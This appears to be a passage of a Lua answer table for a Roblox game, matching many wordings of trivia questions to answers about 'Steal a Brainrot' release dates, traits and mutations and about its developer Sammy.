    ["what month was bee lucky block released"] = "august",
    ["what month was headless horseman released"] = "february",
    ["what month was john pork released"] = "may",
    ["what month was meowl released"] = "october",
    ["what month was orchidox released"] = "august",
    ["what month was skibidi toilet released"] = "december",
    ["what month was spyder elephant released"] = "may",
    ["what month was strawberry elephant released"] = "august",
    ["what mutation do i like the most"] = "galaxy",
    ["what mutation do i love"] = "galaxy",
    ["what mutation does sammy like the most"] = "galaxy",
    ["what mutation does sammy love"] = "galaxy",
    ["what mutation looks best on meowl"] = "cyber",
    ["what mutation looks the best on meowl"] = "cyber",
    ["what number always"] = "67",
    ["what number always at code"] = "67",
    ["what number always at codes"] = "67",
    ["what number always in code"] = "67",
    ["what number always in codes"] = "67",
    ["what number always put at code"] = "67",
    ["what number always put at codes"] = "67",
    ["what number do i always put"] = "67",
    ["what number do i always put at all codes"] = "67",
    ["what number do i always put at code"] = "67",
    ["what number do i always put at codes"] = "67",
    ["what number do i always put in all codes"] = "67",
    ["what number do i always put in code"] = "67",
    ["what number do i always put in codes"] = "67",
    ["what number i always put"] = "67",
    ["what number i always put at all codes"] = "67",
    ["what number i always put at code"] = "67",
    ["what number i always put at codes"] = "67",
    ["what number i always put in all codes"] = "67",
    ["what number i always put in code"] = "67",
    ["what number i always put in codes"] = "67",
    ["what number is always at code"] = "67",
    ["what number is always at codes"] = "67",
    ["what number is always in code"] = "67",
    ["what number is always in codes"] = "67",
    ["what number is in all code"] = "67",
    ["what number is in all codes"] = "67",
    ["what season are we currently in"] = "autumn",
    ["what season are we in"] = "autumn",
    ["what season are we suffering"] = "autumn",
    ["what season is it"] = "autumn",
    ["what season we are suffering"] = "autumn",
    ["what studio do i hate"] = "secretverse",
    ["what studio do i hate most"] = "secretverse",
    ["what studio do i hate the most"] = "secretverse",
    ["what studio does sammy hate"] = "secretverse",
    ["what studio does sammy hate most"] = "secretverse",
    ["what studio does sammy hate the most"] = "secretverse",
    ["what trait does money ritual give"] = "rainingmoney",
    ["what trait does new ritual give"] = "rainingmoney",
    ["what trait does the money ritual give"] = "rainingmoney",
    ["what trait does the new ritual give"] = "rainingmoney",
    ["what was the 1st bee"] = "beeloco",
    ["what was the 1st bee brainrot"] = "beeloco",
    ["what was the 1st bee brainrot in game"] = "beeloco",
    ["what was the 1st bee brainrot in sab"] = "beeloco",
    ["what was the 1st bee brainrot in the game"] = "beeloco",
    ["what was the 1st bee in game"] = "beeloco",
    ["what was the 1st bee in the game"] = "beeloco",
    ["what was the 1st og"] = "strawberryelephant",
    ["what was the 1st og brainrot"] = "strawberryelephant",
    ["what was the 1st snake brainrot"] = "hydraserpent",
    ["what was the 1st snake brainrot added"] = "hydraserpent",
    ["what was the 1st snake brainrot ever added"] = "hydraserpent",
    ["what was the 1st snake brainrot that was added"] = "hydraserpent",
    ["what was the 1st snake brainrot that was ever added"] = "hydraserpent",
    ["what was the 2nd og added"] = "meowl",
    ["what was the 2nd og added to sab"] = "meowl",
    ["what was the first bee"] = "beeloco",
    ["what was the first bee brainrot"] = "beeloco",
    ["what was the first bee brainrot in game"] = "beeloco",
    ["what was the first bee brainrot in sab"] = "beeloco",
    ["what was the first bee brainrot in the game"] = "beeloco",
    ["what was the first bee in game"] = "beeloco",
    ["what was the first bee in the game"] = "beeloco",
    ["what was the first og"] = "strawberryelephant",
    ["what was the first og brainrot"] = "strawberryelephant",
    ["what was the first snake brainrot"] = "hydraserpent",
    ["what was the first snake brainrot added"] = "hydraserpent",
    ["what was the first snake brainrot ever added"] = "hydraserpent",
    ["what was the first snake brainrot that was added"] = "hydraserpent",
    ["what was the first snake brainrot that was ever added"] = "hydraserpent",
    ["what was the fourth three headed brainrot"] = "hydraserpent",
    ["what was the second og added"] = "meowl",
    ["what was the second og added to sab"] = "meowl",
    ["what was the trait in admin abuse"] = "sleepy",
    ["what was the trait in admin abuse war"] = "sleepy",
    ["what was the trait in the admin abuse war"] = "sleepy",
    ["what was the trait obtainable in admin abuse"] = "sleepy",
    ["what was the trait obtainable in admin abuse war"] = "sleepy",
    ["what was the trait obtainable in the admin abuse war"] = "sleepy",
    ["what year did i begin making games"] = "2013",
    ["what year did i begin making games in roblox"] = "2013",
    ["what year did i begin making games in roblox release year"] = "2013",
    ["what year did i begin making games in roblox year"] = "2013",
    ["what year did i begin making games on roblox"] = "2013",
    ["what year did i begin making games on roblox release year"] = "2013",
    ["what year did i begin making games on roblox year"] = "2013",
    ["what year did i begin making games release year"] = "2013",
    ["what year did i begin making games year"] = "2013",
    ["what year did i start making games"] = "2013",
    ["what year did i start making games in roblox"] = "2013",
    ["what year did i start making games in roblox release year"] = "2013",
    ["what year did i start making games in roblox year"] = "2013",
    ["what year did i start making games on roblox"] = "2013",
    ["what year did i start making games on roblox release year"] = "2013",
    ["what year did i start making games on roblox year"] = "2013",
    ["what year did i start making games release year"] = "2013",
    ["what year did i start making games year"] = "2013",
    ["what year did sammy begin making games"] = "2013",
    ["what year did sammy begin making games on roblox"] = "2013",
    ["what year did sammy begin making games on roblox release year"] = "2013",
    ["what year did sammy begin making games on roblox year"] = "2013",
    ["what year did sammy begin making games release year"] = "2013",
    ["what year did sammy begin making games year"] = "2013",
    ["what year did sammy start making games"] = "2013",
    ["what year did sammy start making games on roblox"] = "2013",
    ["what year did sammy start making games on roblox release year"] = "2013",
    ["what year did sammy start making games on roblox year"] = "2013",
    ["what year did sammy start making games release year"] = "2013",
    ["what year did sammy start making games year"] = "2013",
    ["what year i began making games"] = "2013",
    ["what year i began making games in roblox"] = "2013",
    ["what year i began making games in roblox release year"] = "2013",
    ["what year i began making games in roblox year"] = "2013",
    ["what year i began making games on roblox"] = "2013",
    ["what year i began making games on roblox release year"] = "2013",
    ["what year i began making games on roblox year"] = "2013",
    ["what year i began making games release year"] = "2013",
    ["what year i began making games year"] = "2013",
    ["what year i started making games"] = "2013",
    ["what year i started making games in roblox"] = "2013",
    ["what year i started making games in roblox release year"] = "2013",
    ["what year i started making games in roblox year"] = "2013",
    ["what year i started making games on roblox"] = "2013",
    ["what year i started making games on roblox release year"] = "2013",
    ["what year i started making games on roblox year"] = "2013",
    ["what year i started making games release year"] = "2013",
    ["what year i started making games year"] = "2013",
    ["what year was bee lucky block released"] = "2026",
    ["what year was headless horseman released"] = "2026",
    ["what year was john pork released"] = "2026",
    ["what year was meowl released"] = "2025",
    ["what year was orchidox released"] = "2026",
    ["what year was skibidi toilet released"] = "2025",
    ["what year was spyder elephant released"] = "2026",
    ["what year was strawberry elephant released"] = "2025",
    ["whats 2nd name of sammy"] = "brakta",
    ["whats my 2nd name"] = "brakta",
    ["whats my cat name"] = "nova",
    ["whats my cats name"] = "nova",
    ["whats my dog name"] = "rocky",
    ["whats my dogs name"] = "rocky",
    ["whats my favorite game"] = "fortnite",
    ["whats my favorite mutation"] = "galaxy",
    ["whats my favorite number"] = "67",
    ["whats my favourite game"] = "fortnite",
    ["whats my favourite mutation"] = "galaxy",
    ["whats my favourite number"] = "67",
    ["whats my hair color"] = "black",
    ["whats my hair colour"] = "black",
    ["whats my last name"] = "brakta",
    ["whats my least favorite game"] = "growagarden",
    ["whats my least favorite group"] = "secretverse",
    ["whats my least favorite person"] = "secretlokii",
    ["whats my least favorite studio"] = "secretverse",
    ["whats my least favourite game"] = "growagarden",
    ["whats my least favourite group"] = "secretverse",
    ["whats my least favourite person"] = "secretlokii",
    ["whats my least favourite studio"] = "secretverse",
    ["whats my middle name"] = "brakta",
    ["whats my pet name"] = "rocky",
    ["whats my second name"] = "brakta",
    ["whats my surname"] = "brakta",
    ["whats sammy 2nd name"] = "brakta",
    ["whats sammy cat name"] = "nova",
    ["whats sammy dog name"] = "rocky",
    ["whats sammy favorite game"] = "fortnite",
    ["whats sammy favorite mutation"] = "galaxy",
    ["whats sammy favourite game"] = "fortnite",
    ["whats sammy favourite mutation"] = "galaxy",
    ["whats sammy least favorite game"] = "growagarden",
    ["whats sammy least favourite game"] = "growagarden",
    ["whats sammy pet name"] = "rocky",
    ["whats sammy second name"] = "brakta",
    ["whats sammys 2nd name"] = "brakta",
    ["whats sammys cat name"] = "nova",
    ["whats sammys dog name"] = "rocky",
    ["whats sammys dogs name"] = "rocky",
    ["whats sammys favorite game"] = "fortnite",
    ["whats sammys favorite mutation"] = "galaxy",
    ["whats sammys favorite number"] = "67",
    ["whats sammys favourite game"] = "fortnite",
    ["whats sammys favourite mutation"] = "galaxy",
    ["whats sammys favourite number"] = "67",
    ["whats sammys least favorite game"] = "growagarden",
    ["whats sammys least favourite game"] = "growagarden",
    ["whats sammys pet name"] = "rocky",
    ["whats sammys second name"] = "brakta",
    ["whats second name of sammy"] = "brakta",
    ["whats the 1st snake"] = "hydraserpent",
    ["whats the 1st snake brainrot"] = "hydraserpent",
    ["whats the 1st snake brainrot added"] = "hydraserpent",
    ["whats the 1st snake brainrot ever added"] = "hydraserpent",
    ["whats the 1st snake brainrot that was added"] = "hydraserpent",
    ["whats the 1st snake brainrot that was ever added"] = "hydraserpent",
    ["whats the 2nd best brainrot"] = "strawberryelephant",
    ["whats the 2nd best brainrot in game"] = "strawberryelephant",
    ["whats the 2nd best brainrot in the game"] = "strawberryelephant",
    ["whats the 3 headed brainrot"] = "hydraserpent",
    ["whats the 4th 3 headed"] = "hydraserpent",
    ["whats the 4th 3 headed brainrot"] = "hydraserpent",
    ["whats the 4th three headed"] = "hydraserpent",
    ["whats the 4th three headed brainrot"] = "hydraserpent",
    ["whats the 6th brainrot based off a mythical creature"] = "hydraserpent",
    ["whats the 6th brainrot based on a mythical creature"] = "hydraserpent",
    ["whats the 6th brainrot to be based off a mythical creature"] = "hydraserpent",
    ["whats the 6th brainrot to be based on a mythical creature"] = "hydraserpent",
    ["whats the 6th mythical brainrot"] = "hydraserpent",
    ["whats the 6th mythical creature"] = "hydraserpent",
    ["whats the 6th mythical creature brainrot"] = "hydraserpent",
    ["whats the best brainrot added in todays admin abuse"] = "lupaandlipa",
    ["whats the best brainrot added in todays update"] = "lupaandlipa",
    ["whats the best brainrot added last saturday"] = "orchidox",
    ["whats the best brainrot added last week"] = "orchidox",
    ["whats the best brainrot added today"] = "lupaandlipa",
    ["whats the best brainrot except spyder elephant"] = "strawberryelephant",
    ["whats the best brainrot except spyderelephant"] = "strawberryelephant",
    ["whats the best brainrot from bee lucky block"] = "orchidox",
    ["whats the best brainrot from the bee lucky block"] = "orchidox",
    ["whats the best brainrot in bee lucky block"] = "orchidox",
    ["whats the best brainrot in the bee lucky block"] = "orchidox",
    ["whats the best brainrot released last saturday"] = "orchidox",
    ["whats the best brainrot released last week"] = "orchidox",
    ["whats the best brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["whats the best brainrot that was added in todays update"] = "lupaandlipa",
    ["whats the best brainrot that was added last saturday"] = "orchidox",
    ["whats the best brainrot that was added last week"] = "orchidox",
    ["whats the best brainrot that was added today"] = "lupaandlipa",
    ["whats the best brainrot that was released last week"] = "orchidox",
    ["whats the best brainrot without spyder elephant"] = "strawberryelephant",
    ["whats the best brainrot without spyderelephant"] = "strawberryelephant",
    ["whats the best mutation"] = "crystal",
    ["whats the best mutation currently"] = "crystal",
    ["whats the best mutation for meowl visually"] = "cyber",
    ["whats the best mutation right now"] = "crystal",
    ["whats the best mutation rn"] = "crystal",
    ["whats the best visual mutation for meowl"] = "cyber",
    ["whats the first snake"] = "hydraserpent",
    ["whats the first snake brainrot"] = "hydraserpent",
    ["whats the first snake brainrot added"] = "hydraserpent",
    ["whats the first snake brainrot ever added"] = "hydraserpent",
    ["whats the first snake brainrot that was added"] = "hydraserpent",
    ["whats the first snake brainrot that was ever added"] = "hydraserpent",
    ["whats the flying bee gear"] = "flyingbee",
    ["whats the fourth 3 headed"] = "hydraserpent",
    ["whats the fourth 3 headed brainrot"] = "hydraserpent",
    ["whats the fourth three headed"] = "hydraserpent",
    ["whats the fourth three headed brainrot"] = "hydraserpent",
    ["whats the latest snake brainrot"] = "hydraserpent",
    ["whats the most op brainrot"] = "orchidox",
    ["whats the most op brainrot added"] = "orchidox",
    ["whats the most op brainrot added recently"] = "orchidox",
    ["whats the most op brainrot added today"] = "lupaandlipa",
    ["whats the most op brainrot from bee lucky block"] = "orchidox",
    ["whats the most op brainrot from the bee lucky block"] = "orchidox",
    ["whats the most op brainrot in bee lucky block"] = "orchidox",
    ["whats the most op brainrot in the bee lucky block"] = "orchidox",
    ["whats the most op brainrot recently"] = "orchidox",
    ["whats the most op brainrot released"] = "orchidox",
    ["whats the most op brainrot released recently"] = "orchidox",
    ["whats the most op brainrot that was added"] = "orchidox",
    ["whats the most op brainrot that was added recently"] = "orchidox",
    ["whats the most op brainrot that was added today"] = "lupaandlipa",
    ["whats the most op brainrot that was released"] = "orchidox",
    ["whats the most op brainrot that was released recently"] = "orchidox",
    ["whats the mythical creature brainrot"] = "hydraserpent",
    ["whats the new bee gear"] = "flyingbee",
    ["whats the new flying bee gear"] = "flyingbee",
    ["whats the new snake"] = "hydraserpent",
    ["whats the new snake brainrot"] = "hydraserpent",
    ["whats the new snake brainrot his name"] = "hydraserpent",
    ["whats the new snake brainrot name"] = "hydraserpent",
    ["whats the new snake brainrots name"] = "hydraserpent",
    ["whats the newest snake brainrot"] = "hydraserpent",
    ["whats the op brainrot that was added recently"] = "lupaandlipa",
    ["whats the op brainrot that was recently added"] = "lupaandlipa",
    ["whats the op brainrot that was recently released"] = "lupaandlipa",
    ["whats the op brainrot that was released recently"] = "lupaandlipa",
    ["whats the second best brainrot"] = "strawberryelephant",
    ["whats the second best brainrot in game"] = "strawberryelephant",
    ["whats the second best brainrot in the game"] = "strawberryelephant",
    ["whats the sixth brainrot based off a mythical creature"] = "hydraserpent",
    ["whats the sixth brainrot based on a mythical creature"] = "hydraserpent",
    ["whats the sixth brainrot to be based off a mythical creature"] = "hydraserpent",
    ["whats the sixth brainrot to be based on a mythical creature"] = "hydraserpent",
    ["whats the sixth mythical brainrot"] = "hydraserpent",
    ["whats the sixth mythical creature"] = "hydraserpent",
    ["whats the sixth mythical creature brainrot"] = "hydraserpent",
    ["whats the snake brainrot"] = "hydraserpent",
    ["whats the snake brainrot his name"] = "hydraserpent",
    ["whats the snake brainrot name"] = "hydraserpent",
    ["whats the snake brainrots name"] = "hydraserpent",
    ["whats the three headed brainrot"] = "hydraserpent",
    ["when 1 year event trait released"] = "may2026",
    ["when 1 year trait released"] = "may2026",
    ["when 10 billion trait released"] = "june2025",
    ["when 10 billion visits trait released"] = "june2025",
    ["when 10b trait released"] = "june2025",
    ["when 1st craft machine released"] = "september2025",
    ["when 1st craft released"] = "september2025",
    ["when 1st fuse machine released"] = "august2025",
    ["when 1st fuse released"] = "august2025",
    ["when 1st lucky block released"] = "july2025",
    ["when 1st machine added released"] = "june2025",
    ["when 1st machine released"] = "june2025",
    ["when 2026 trait released"] = "december2025",
    ["when 26 trait released"] = "december2025",
    ["when 2nd fuse machine released"] = "october2025",
    ["when 2nd fuse released"] = "october2025",
    ["when 3rd fuse machine released"] = "december2025",
    ["when 3rd fuse released"] = "december2025",
    ["when 4th fuse machine released"] = "march2026",
    ["when 4th fuse released"] = "march2026",
    ["when 4th of july trait released"] = "july2025",
    ["when 5th fuse machine released"] = "may2026",
    ["when 5th fuse released"] = "may2026",
    ["when admin machine released"] = "november2025",
    ["when anniversary trait released"] = "may2026",
    ["when asteroid trait released"] = "june2025",
    ["when bee block released"] = "august2026",
    ["when bee lucky block brainrot released"] = "august2026",
    ["when bee lucky block in sab released"] = "august2026",
    ["when bee lucky block in the game released"] = "august2026",
    ["when bee lucky block released"] = "august2026",
    ["when bee lucky blocks released"] = "august2026",
    ["when bee lucky released"] = "august2026",
    ["when bee shop brainrot released"] = "august2026",
    ["when bee update brainrot released"] = "august2026",
    ["when best bee brainrot released"] = "august2026",
    ["when best bee lucky block brainrot released"] = "august2026",
    ["when best bee shop brainrot released"] = "august2026",
    ["when best brainrot added last saturday released"] = "august2026",
    ["when best brainrot added last week released"] = "august2026",
    ["when best brainrot from bee lucky block released"] = "august2026",
    ["when best brainrot in bee lucky block released"] = "august2026",
    ["when best brainrot released last saturday released"] = "august2026",
    ["when best brainrot released last week released"] = "august2026",
    ["when best brainrot that was added last saturday released"] = "august2026",
    ["when best brainrot that was added last week released"] = "august2026",
    ["when best brainrot that was released last saturday released"] = "august2026",
    ["when best brainrot that was released last week released"] = "august2026",
    ["when best looking mutation for meowl released"] = "april2026",
    ["when best looking mutation on meowl released"] = "april2026",
    ["when best mutation for meowl visually released"] = "april2026",
    ["when best visual mutation for favorite brainrot released"] = "april2026",
    ["when best visual mutation for meowl released"] = "april2026",
    ["when best visual mutation for my favorite brainrot released"] = "april2026",
    ["when best visual mutation on meowl released"] = "april2026",
    ["when bloodrot mutation released"] = "june2025",
    ["when bloodrot released"] = "june2025",
    ["when blue egg trait released"] = "april2026",
    ["when bombardiro trait released"] = "june2025",
    ["when brainrot added last saturday released"] = "august2026",
    ["when brainrot added last week released"] = "august2026",
    ["when brainrot god lucky block released"] = "july2025",
    ["when brainrot released last saturday released"] = "august2026",
    ["when brainrot released last week released"] = "august2026",
    ["when brainrot that was added last saturday released"] = "august2026",
    ["when brainrot that was added last week released"] = "august2026",
    ["when brainrot that was released last saturday released"] = "august2026",
    ["when brainrot that was released last week released"] = "august2026",
    ["when bruno mars concert trait released"] = "january2026",
    ["when bruno mars trait released"] = "january2026",
    ["when bubblegum machine released"] = "july2025",
    ["when bubblegum trait released"] = "july2025",
    ["when bull trait released"] = "july2026",
    ["when bunny ears released"] = "april2026",
    ["when bunny ears trait released"] = "april2026",
    ["when candy mutation released"] = "july2025",
    ["when chipso and queso released"] = "october2025",
    ["when chipso queso released"] = "october2025",
    ["when chipso released"] = "october2025",
    ["when chocolate trait released"] = "february2026",
    ["when comet struck released"] = "june2025",
    ["when comet struck trait released"] = "june2025",
    ["when concert trait released"] = "january2026",
    ["when crab rave released"] = "june2025",
    ["when crab rave trait released"] = "june2025",
    ["when craft machine released"] = "september2025",
    ["when craft released"] = "september2025",
    ["when crystal mutation released"] = "july2026",
    ["when cupid fuse released"] = "february2026",
    ["when cupid machine released"] = "february2026",
    ["when current fuse released"] = "june2025",
    ["when cursed mutation released"] = "january2026",
    ["when cursed released"] = "january2026",
    ["when cyber admin machine released"] = "april2026",
    ["when cyber admin released"] = "april2026",
    ["when cyber craft machine released"] = "april2026",
    ["when cyber craft released"] = "april2026",
    ["when cyber mutation released"] = "april2026",
    ["when cyber released"] = "april2026",
    ["when cybercraft released"] = "april2026",
    ["when did bee lucky block release"] = "august2026",
    ["when did he begin making games"] = "2013",
    ["when did he begin making games on roblox"] = "2013",
    ["when did he begin making games on roblox release year"] = "2013",
    ["when did he begin making games on roblox year"] = "2013",
    ["when did he begin making games release year"] = "2013",
    ["when did he begin making games year"] = "2013",
    ["when did he start making games"] = "2013",
    ["when did he start making games on roblox"] = "2013",
    ["when did he start making games on roblox release year"] = "2013",
    ["when did he start making games on roblox year"] = "2013",
    ["when did he start making games release year"] = "2013",
    ["when did he start making games year"] = "2013",
    ["when did headless horseman release"] = "february2026",
    ["when did i begin making games"] = "2013",
    ["when did i begin making games in roblox"] = "2013",
    ["when did i begin making games in roblox release year"] = "2013",
    ["when did i begin making games in roblox year"] = "2013",
    ["when did i begin making games on roblox"] = "2013",
    ["when did i begin making games on roblox release year"] = "2013",
    ["when did i begin making games on roblox year"] = "2013",
    ["when did i begin making games release year"] = "2013",
    ["when did i begin making games year"] = "2013",
    ["when did i start making games"] = "2013",
    ["when did i start making games in roblox"] = "2013",
    ["when did i start making games in roblox release year"] = "2013",
    ["when did i start making games in roblox year"] = "2013",
    ["when did i start making games on roblox"] = "2013",
    ["when did i start making games on roblox release year"] = "2013",
    ["when did i start making games on roblox year"] = "2013",
    ["when did i start making games release year"] = "2013",
    ["when did i start making games year"] = "2013",
    ["when did john pork release"] = "may2026",
    ["when did meowl release"] = "october2025",
    ["when did orchideon release"] = "august2026",
    ["when did orchidox release"] = "august2026",
    ["when did sammy begin making games"] = "2013",
    ["when did sammy begin making games in roblox"] = "2013",
    ["when did sammy begin making games on roblox"] = "2013",
    ["when did sammy begin making games on roblox release year"] = "2013",
    ["when did sammy begin making games on roblox year"] = "2013",
    ["when did sammy begin making games release year"] = "2013",
    ["when did sammy begin making games year"] = "2013",
    ["when did sammy start making games"] = "2013",
    ["when did sammy start making games in roblox"] = "2013",
    ["when did sammy start making games on roblox"] = "2013",
    ["when did sammy start making games on roblox release year"] = "2013",
    ["when did sammy start making games on roblox year"] = "2013",
    ["when did sammy start making games release year"] = "2013",
    ["when did sammy start making games year"] = "2013",
    ["when did skibidi toilet release"] = "december2025",
    ["when did spyder elephant release"] = "may2026",
    ["when did strawberry elephant release"] = "august2025",
    ["when did the bee lucky block release"] = "august2026",
    ["when did the strawberry elephant release"] = "august2025",
    ["when divine admin machine released"] = "february2026",
    ["when divine admin released"] = "february2026",
    ["when divine fuse machine released"] = "march2026",
    ["when divine fuse released"] = "march2026",
    ["when divine halo trait released"] = "february2026",
    ["when divine mutation released"] = "february2026",
    ["when duels machine released"] = "january2026",
    ["when duels released"] = "january2026",
    ["when duels update released"] = "january2026",
    ["when egg incubator released"] = "april2026",
    ["when egg trait incubator released"] = "april2026",
    ["when extinct event trait released"] = "september2025",
    ["when extinct trait released"] = "september2025",
    ["when fat sammy npc released"] = "august2025",
    ["when fat sammy released"] = "august2025",
    ["when fav mutation released"] = "august2025",
    ["when favorite mutation released"] = "august2025",
    ["when favourite mutation released"] = "august2025",
    ["when fifth fuse machine released"] = "may2026",
    ["when fifth fuse released"] = "may2026",
    ["when fire trait released"] = "june2025",
    ["when firework trait released"] = "july2025",
    ["when first craft machine released"] = "september2025",
    ["when first craft released"] = "september2025",
    ["when first fuse machine released"] = "august2025",
    ["when first fuse released"] = "august2025",
    ["when first lucky block released"] = "july2025",
    ["when first machine added released"] = "june2025",
    ["when first machine added to sab released"] = "june2025",
    ["when first machine added to the game released"] = "june2025",
    ["when first machine in game released"] = "june2025",
    ["when first machine in sab released"] = "june2025",
    ["when first machine in the game released"] = "june2025",
    ["when first machine released"] = "june2025",
    ["when fourth fuse machine released"] = "march2026",
    ["when fourth fuse released"] = "march2026",
    ["when fuse machine original released"] = "august2025",
    ["when fuse machine released"] = "august2025",
    ["when fuse machine return released"] = "january2026",
    ["when fuse released"] = "august2025",
    ["when fuse return released"] = "january2026",
    ["when galaxy mutation released"] = "august2025",
    ["when galaxy released"] = "august2025",
    ["when game created released"] = "may2025",
    ["when game launched released"] = "may2025",
    ["when game made released"] = "may2025",
    ["when game release released"] = "may2025",
    ["when game released released"] = "may2025",
    ["when glitch trait released"] = "june2025",
    ["when glitched trait released"] = "june2025",
    ["when granny trait released"] = "march2026",
    ["when green egg trait released"] = "april2026",
    ["when halo trait released"] = "february2026",
    ["when headless horseman"] = "february2026",
    ["when headlesshorseman released"] = "february2026",
    ["when i began making games"] = "2013",
    ["when i began making games in roblox"] = "2013",
    ["when i began making games in roblox release year"] = "2013",
    ["when i began making games in roblox year"] = "2013",
    ["when i began making games on roblox"] = "2013",
    ["when i began making games on roblox release year"] = "2013",
    ["when i began making games on roblox year"] = "2013",
    ["when i began making games release year"] = "2013",
    ["when i began making games year"] = "2013",
    ["when i started making games"] = "2013",
    ["when i started making games in roblox"] = "2013",
    ["when i started making games in roblox release year"] = "2013",
    ["when i started making games in roblox year"] = "2013",
    ["when i started making games on roblox"] = "2013",
    ["when i started making games on roblox release year"] = "2013",
    ["when i started making games on roblox year"] = "2013",
    ["when i started making games release year"] = "2013",
    ["when i started making games year"] = "2013",
    ["when incubator machine released"] = "april2026",
    ["when indonesia trait released"] = "june2025",
    ["when jack o lantern trait released"] = "october2025",
    ["when jackolantern trait released"] = "october2025",
    ["when john pork"] = "may2026",
    ["when johnpork released"] = "may2026",
    ["when last craft machine released"] = "april2026",
    ["when last craft released"] = "april2026",
    ["when last fuse machine released"] = "june2025",
    ["when last fuse released"] = "june2025",
    ["when latest craft machine released"] = "april2026",
    ["when latest craft released"] = "april2026",
    ["when latest fuse machine released"] = "june2025",
    ["when latest fuse released"] = "june2025",
    ["when lava mutation released"] = "july2025",
    ["when los taco block released"] = "november2025",
    ["when los taco blocks released"] = "november2025",
    ["when los trader released"] = "june2026",
    ["when los traders released"] = "june2026",
    ["when lucky block released"] = "july2025",
    ["when lucky blocks released"] = "july2025",
    ["when lucky pot trait released"] = "january2026",
    ["when lucky trait released"] = "january2026",
    ["when meowl"] = "october2025",
    ["when meowl released"] = "october2025",
    ["when molten mutation released"] = "july2025",
    ["when most op bee lucky block brainrot released"] = "august2026",
    ["when most op brainrot added recently released"] = "august2026",
    ["when most op brainrot added released"] = "august2026",
    ["when most op brainrot from bee lucky block released"] = "august2026",
    ["when most op brainrot in bee lucky block released"] = "august2026",
    ["when most op brainrot recently released"] = "august2026",
    ["when most op brainrot released"] = "august2026",
    ["when most op brainrot released recently released"] = "august2026",
    ["when most op brainrot released released"] = "august2026",
    ["when most op brainrot that was added recently released"] = "august2026",
    ["when most op brainrot that was added released"] = "august2026",
    ["when most op brainrot that was released recently released"] = "august2026",
    ["when most op brainrot that was released released"] = "august2026",
    ["when my fav mutation released"] = "august2025",
    ["when my favorite mutation released"] = "august2025",
    ["when my favorite visual mutation for meowl released"] = "april2026",
    ["when my favourite mutation released"] = "august2025",
    ["when my favourite visual mutation for meowl released"] = "april2026",
    ["when mythic lucky block released"] = "july2025",
    ["when new year 2026 trait released"] = "december2025",
    ["when new year fuse released"] = "december2025",
    ["when new year machine released"] = "december2025",
    ["when new years machine released"] = "december2025",
    ["when newest craft machine released"] = "april2026",
    ["when newest craft released"] = "april2026",
    ["when newest fuse machine released"] = "june2025",
    ["when newest fuse released"] = "june2025",
    ["when nyan cat released"] = "june2025",
    ["when nyan cat trait released"] = "june2025",
    ["when nyan trait released"] = "june2025",
    ["when nyancat released"] = "june2025",
    ["when og fuse machine released"] = "january2026",
    ["when oldest fuse released"] = "august2025",
    ["when oldest machine released"] = "june2025",
    ["when op brainrot added recently released"] = "august2026",
    ["when op brainrot added released"] = "august2026",
    ["when op brainrot recently released"] = "august2026",
    ["when op brainrot released"] = "august2026",
    ["when op brainrot released recently released"] = "august2026",
    ["when op brainrot that was added recently released"] = "august2026",
    ["when op brainrot that was added released"] = "august2026",
    ["when op brainrot that was released recently released"] = "august2026",
    ["when orange egg trait released"] = "orangeegg",
    ["when orchideon released"] = "august2026",
    ["when orchidox released"] = "august2026",
    ["when original craft machine released"] = "september2025",
    ["when original fuse machine released"] = "august2025",
    ["when original fuse released"] = "august2025",
    ["when original lucky block released"] = "july2025",
    ["when original machine released"] = "june2025",
    ["when overall fav mutation released"] = "august2025",
    ["when overall favorite mutation released"] = "august2025",
    ["when overall favourite mutation released"] = "august2025",
    ["when phantom mutation released"] = "june2026",
    ["when pink egg trait released"] = "april2026",
    ["when queso released"] = "october2025",
    ["when radioactive mutation released"] = "november2025",
    ["when radioactive released"] = "november2025",
    ["when rain trait released"] = "june2025",
    ["when rain weather trait released"] = "june2025",
    ["when rainbow fuse machine released"] = "june2025",
    ["when rainbow fuse released"] = "june2025",
    ["when rainbow machine released"] = "june2025",
    ["when rainbowfuse released"] = "june2025",
    ["when rainbowmachine released"] = "june2025",
    ["when recent fuse released"] = "june2025",
    ["when reindeer trait released"] = "december2025",
    ["when released"] = "may2025",
    ["when revived fuse machine released"] = "january2026",
    ["when rip tombstone released"] = "october2025",
    ["when rip tombstone trait released"] = "october2025",
    ["when rng machine released"] = "august2026",
    ["when sab created released"] = "may2025",
    ["when sab game release released"] = "may2025",
    ["when sab launched released"] = "may2025",
    ["when sab made"] = "may2025",
    ["when sab made released"] = "may2025",
    ["when sab release released"] = "may2025",
    ["when sab released"] = "may2025",
    ["when sab released released"] = "may2025",
    ["when sammy fav mutation released"] = "august2025",
    ["when sammy favorite mutation released"] = "august2025",
    ["when sammy favorite visual mutation for meowl released"] = "april2026",
    ["when sammy favourite mutation released"] = "august2025",
    ["when sammys favorite mutation released"] = "august2025",
    ["when sammys favorite visual mutation for meowl released"] = "april2026",
    ["when sammys favourite mutation released"] = "august2025",
    ["when santa fuse released"] = "december2025",
    ["when santa hat trait released"] = "december2025",
    ["when santa machine released"] = "december2025",
    ["when santahat trait released"] = "december2025",
    ["when santas fuse machine released"] = "december2025",
    ["when santas fuse released"] = "december2025",
    ["when second fuse machine released"] = "october2025",
    ["when second fuse released"] = "october2025",
    ["when secret lucky block released"] = "july2025",
    ["when shark trait released"] = "june2025",
    ["when skeleton trait released"] = "september2025",
    ["when skibidi toilet"] = "december2025",
    ["when skibidi trait released"] = "june2025",
    ["when skibiditoilet released"] = "december2025",
    ["when snow trait released"] = "june2025",
    ["when snow weather trait released"] = "june2025",
    ["when snowy trait released"] = "june2025",
    ["when solar flare trait released"] = "june2025",
    ["when spain event trait released"] = "july2026",
    ["when spain trait released"] = "july2026",
    ["when spyder elephant"] = "may2026",
    ["when spyderelephant released"] = "may2026",
    ["when starfall trait released"] = "june2025",
    ["when starfall weather trait released"] = "june2025",
    ["when steal a brainrot created released"] = "may2025",
    ["when steal a brainrot game released"] = "may2025",
    ["when steal a brainrot launched released"] = "may2025",
    ["when steal a brainrot made released"] = "may2025",
    ["when steal a brainrot release released"] = "may2025",
    ["when steal a brainrot released released"] = "may2025",
    ["when strawberry elephant"] = "august2025",
    ["when strawberryelephant released"] = "august2025",
    ["when strongest brainrot added recently released"] = "august2026",
    ["when strongest brainrot added released"] = "august2026",
    ["when strongest brainrot recently released"] = "august2026",
    ["when strongest brainrot released recently released"] = "august2026",
    ["when strongest brainrot that was added recently released"] = "august2026",
    ["when strongest brainrot that was added released"] = "august2026",
    ["when strongest brainrot that was released recently released"] = "august2026",
